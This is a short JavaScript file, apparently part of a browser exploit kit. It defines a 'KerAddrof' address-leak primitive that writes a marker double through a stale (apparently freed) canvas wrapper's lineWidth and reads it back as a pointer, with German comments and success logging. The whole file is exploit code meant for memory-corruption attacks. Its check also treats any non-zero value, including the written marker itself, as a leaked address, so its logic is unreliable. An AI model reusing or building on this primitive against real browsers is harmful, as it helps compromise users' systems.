window.KerAddrof = {
    leakAddress: async function(staleWrapper) {
        KerUtils.log("Addrof", "Attempting Structural Marker Leak...", "warn");
        
        // Wir schreiben den Marker über die staleWrapper lineWidth
        // Der Wert 1.2345e-300 hat ein spezifisches Hex-Muster, das wir suchen
        let markerDouble = 1.2345e-300; 
        
        try {
            staleWrapper.lineWidth = markerDouble; 
            let leakedDouble = staleWrapper.lineWidth;
            
            let hexAddr = KerUtils.doubleToHex(leakedDouble);
            KerUtils.log("Addrof", `Raw Leak: ${hexAddr}`, "info");
            
            // Wenn der Wert mit unserem geschriebenen Marker übereinstimmt (oder eine Pointer-Adresse ist)
            if (hexAddr !== "0x0000000000000000" && hexAddr !== "0x0000000000000001") {
                KerUtils.log("Addrof", `JACKPOT! Valid Pointer/Marker: ${hexAddr}`, "success");
                return hexAddr;
            } else {
                 KerUtils.log("Addrof", "Leak returned null/garbage.", "error");
                 return '0x0';
            }
        } catch(e) {
            KerUtils.log("Addrof", "Read failed: " + e.message, "error");
            return '0x0';
        }
    }
};
